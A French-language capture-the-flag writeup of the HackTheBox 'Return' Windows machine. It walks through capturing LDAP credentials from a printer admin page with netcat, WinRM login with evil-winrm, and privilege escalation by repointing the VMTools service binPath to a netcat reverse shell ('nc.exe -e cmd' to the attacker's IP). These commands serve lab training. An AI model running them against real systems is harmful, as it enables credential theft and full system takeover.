---
description: >-
  Return HackTheBox Easy Windows machine writeup covering Network Printer Abuse, abusing Server Operators Group, and Service Configuration Manipulation, with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Return HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Return" %}

{% hint style="warning" %}
**Skills:**

* Network Printer Abuse
* Abusing Server Operators Group
* Service Configuration Manipulation
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2439).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2440).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.108 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2441).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard.

<figure><img src="../../../.gitbook/assets/image (2442).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p53,80,88,135,139,389,445,464,593,636,3268,5985,9389,47001,49664,49665,49666,49668,49671,49674,49675,49679,49682,4969 10.10.11.108 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2443).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP

<figure><img src="../../../.gitbook/assets/image (2444).png" alt="" width="563"><figcaption></figcaption></figure>

#### Port 80:

<figure><img src="../../../.gitbook/assets/image (2445).png" alt=""><figcaption></figcaption></figure>

## Network Printer Abuse

Dans les paramètres du port 80, on découvre une configuration de serveur pointant vers `print.return.local` via le port 389.

<figure><img src="../../../.gitbook/assets/image (2446).png" alt=""><figcaption></figcaption></figure>

**Écoute sur le Port 389**\
En plaçant `netcat` en écoute sur le port 389

```bash
nc -nlvp 389
```

* Une connexion est reçue, révélant les identifiants d’un utilisateur `svc-printer` avec le mot de passe `1edFg43012!!`.

<figure><img src="../../../.gitbook/assets/image (2447).png" alt="" width="542"><figcaption></figcaption></figure>

**Vérification des Identifiants avec WinRM**

Le port WinRM (5985) étant ouvert, on vérifie la validité des identifiants avec `crackmapexec` :

```bash
crackmapexec winrm 10.10.11.108 -u 'svc-printer' -p '1edFg43012!!'
```

* La réponse "pwned" confirme la validité des identifiants.

<figure><img src="../../../.gitbook/assets/image (2448).png" alt=""><figcaption></figcaption></figure>

**Connexion via Evil-WinRM**

Utilisation de `evil-winrm` pour obtenir une session shell avec `svc-printer` :

<pre class="language-bash"><code class="lang-bash"><strong>evil-winrm -i 10.10.11.108 -u 'svc-printer' -p '1edFg43012!!'
</strong></code></pre>

<figure><img src="../../../.gitbook/assets/image (2449).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2450).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation (Integrity Levels):

{% embed url="https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/integrity-levels" %}

**Vérification des Groupes d’Appartenance**\
La commande `whoami /groups` indique que l’utilisateur appartient au groupe `Mandatory Label\High Mandatory Level`, ce qui lui permet de gérer les services.

<figure><img src="../../../.gitbook/assets/image (2451).png" alt=""><figcaption></figcaption></figure>

**Manipulation de Services pour l'Privilege Escalation**\
L'utilisateur peut potentiellement modifier un service et le redémarrer pour exécuter une commande avec des privilèges plus élevés.

<figure><img src="../../../.gitbook/assets/image (1102).png" alt=""><figcaption></figcaption></figure>

**Tentative de Création d'un Service**\
Une tentative de création d’un service de reverse shell est effectuée avec `sc.exe`, mais sans les droits nécessaires :

<pre class="language-powershell"><code class="lang-powershell"><strong>sc.exe create reverse binPath="C:\Users\svc-printer\Desktop\nc.exe -e cmd 10.10.14.26 443"
</strong></code></pre>

<figure><img src="../../../.gitbook/assets/image (1105).png" alt=""><figcaption></figcaption></figure>

**Modification du Service VMTools**\
Pour exploiter un service existant, `nc.exe` est transféré sur la machine cible, puis le service `VMTools` est modifié pour exécuter un reverse shell :

* **Transfert de Netcat**

```bash
cp /home/jordan/Desktop/htb/artic/scripts/netcat/nc.exe .
```

```powershell
upload /home/jordan/Desktop/htb/return/content/nc.exe
```

<figure><img src="../../../.gitbook/assets/image (1104).png" alt=""><figcaption></figcaption></figure>

L'idée ici est de rediriger l'exécutable d'un service pour qu'il exécute une commande de reverse shell, te donnant ainsi potentiellement une session avec des privilèges élevés si le service s'exécute avec des privilèges `SYSTEM`.

```powershell
sc.exe config VMTools binPath="C:\Users\svc-printer\Desktop\nc.exe -e cmd 10.10.14.26 443"
```

<figure><img src="../../../.gitbook/assets/image (1107).png" alt=""><figcaption></figcaption></figure>

**Redémarrage du Service**\
Après configuration, le service est redémarré pour lancer le shell :

<pre class="language-powershell"><code class="lang-powershell">sc.exe stop VMTools
<strong>sc.exe start VMTools
</strong></code></pre>

Mise en écoute sur le port 443 pour capter la connexion entrante :

```bash
sudo rlwrap nc -nlvp 443
```

<figure><img src="../../../.gitbook/assets/image (1106).png" alt=""><figcaption></figcaption></figure>

### Flag root :)

<figure><img src="../../../.gitbook/assets/image (1108).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1109).png" alt="" width="536"><figcaption></figcaption></figure>
